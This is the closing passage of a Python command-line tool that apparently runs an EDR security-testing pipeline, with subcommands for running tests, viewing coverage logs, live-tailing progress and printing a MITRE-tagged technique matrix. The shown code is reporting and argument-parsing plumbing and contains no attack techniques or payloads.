               started_at=RUN_META.get("started_at"),
               duration_s=_run_duration_s(),
               sensor_restarts=sum(1 for e in SENSOR_LOG if e.get("restarted")),
               rules=dict(rules), rules_verified=rules_verified,
               coverage_with_rules_pct=round(
                   ((len(detected) + len(rules_verified)) / len(tested) * 100) if tested else 0.0, 1))


def _run_duration_s():
    """Seconds since the run started (wall clock: includes any pause or suspend)."""
    try:
        started = datetime.fromisoformat(RUN_META.get("started_at") or "")
    except (TypeError, ValueError):
        return None
    return round((datetime.now(timezone.utc) - started).total_seconds(), 1)


def show_status(engagement: str):
    cov = read_vault(engagement, "edr-coverage.md")
    print(cov or "No coverage data yet.")


def watch_live(engagement: str, interval: int = 4):
    """Live tail of coverage log + latest report excerpt. Ctrl-C to stop."""
    import time as _time
    seen_lines = 0
    print(f"[watch] following {engagement} — Ctrl-C to stop\n")
    while True:
        cov_path = vault_path(engagement, "edr-coverage.md")
        rep_path = vault_path(engagement, "edr-report.md")
        if cov_path.exists():
            lines = cov_path.read_text().splitlines()
            new = lines[seen_lines:]
            if new:
                for ln in new:
                    print(ln)
                seen_lines = len(lines)
        if rep_path.exists():
            # Print last 10 lines of report when it appears
            rep_lines = rep_path.read_text().splitlines()
            print("\n--- latest report (tail) ---")
            for ln in rep_lines[-10:]:
                print(ln)
            print("---\n")
            break  # report written = pipeline done
        _time.sleep(interval)


def show_matrix(target_os: str | None = None):
    techs = [t for t in TECHNIQUE_MATRIX
             if (not target_os or t["os"] == target_os)
             and t["id"] not in EXCLUDED_IDS]
    print(f"{'ID':<12} {'OS':<8} {'Sev':<10} {'MITRE':<12} Name")
    print("-" * 80)
    for t in techs:
        print(f"{t['id']:<12} {t['os']:<8} {t['severity']:<10} {t['mitre']:<12} {t['name']}")


# ── CLI ───────────────────────────────────────────────────────────────────────

def main():
    p = argparse.ArgumentParser(description="EDR security testing pipeline")
    sub = p.add_subparsers(dest="cmd")

    run_p = sub.add_parser("run", help="Run full EDR test pipeline")
    run_p.add_argument("--engagement", required=True)
    run_p.add_argument("--edr",  required=True, choices=list(EDR_PROFILES.keys()),
                       help="EDR product name")
    run_p.add_argument("--os",   required=True, choices=["linux", "windows"])
    run_p.add_argument("--only", nargs="+", metavar="ID",
                       help="Run only specific technique IDs e.g. EBPF-01 WIN-08")
    run_p.add_argument("--parallel", action="store_true", default=True,
                       help="Run techniques in parallel, up to 5 concurrent (default: on)")
    run_p.add_argument("--no-parallel", dest="parallel", action="store_false",
                       help="Disable parallel execution (serial mode)")

    sub.add_parser("status", help="Show coverage log").add_argument("--engagement", required=True)

    mx_p = sub.add_parser("matrix", help="Print technique matrix")
    mx_p.add_argument("--os", choices=["linux", "windows"])

    watch_p = sub.add_parser("watch", help="Live-tail coverage log while pipeline runs")
    watch_p.add_argument("--engagement", required=True)
    watch_p.add_argument("--interval", type=int, default=4, help="Poll interval seconds")

    args = p.parse_args()

    if args.cmd == "run":
        run_pipeline(args.engagement, args.edr, args.os,
                     technique_ids=args.only, parallel=args.parallel)
        # 0 = complete, 2 = aborted at preflight, 3 = stopped on a sensor failure.
        # An abort used to exit 0 like a success, so scripts could not tell.
        sys.exit(RUN_OUTCOME["code"])
    elif args.cmd == "watch":
        watch_live(args.engagement, args.interval)
    elif args.cmd == "status":
        show_status(args.engagement)
    elif args.cmd == "matrix":
        show_matrix(getattr(args, "os", None))
    else:
        p.print_help()


if __name__ == "__main__":
    main()
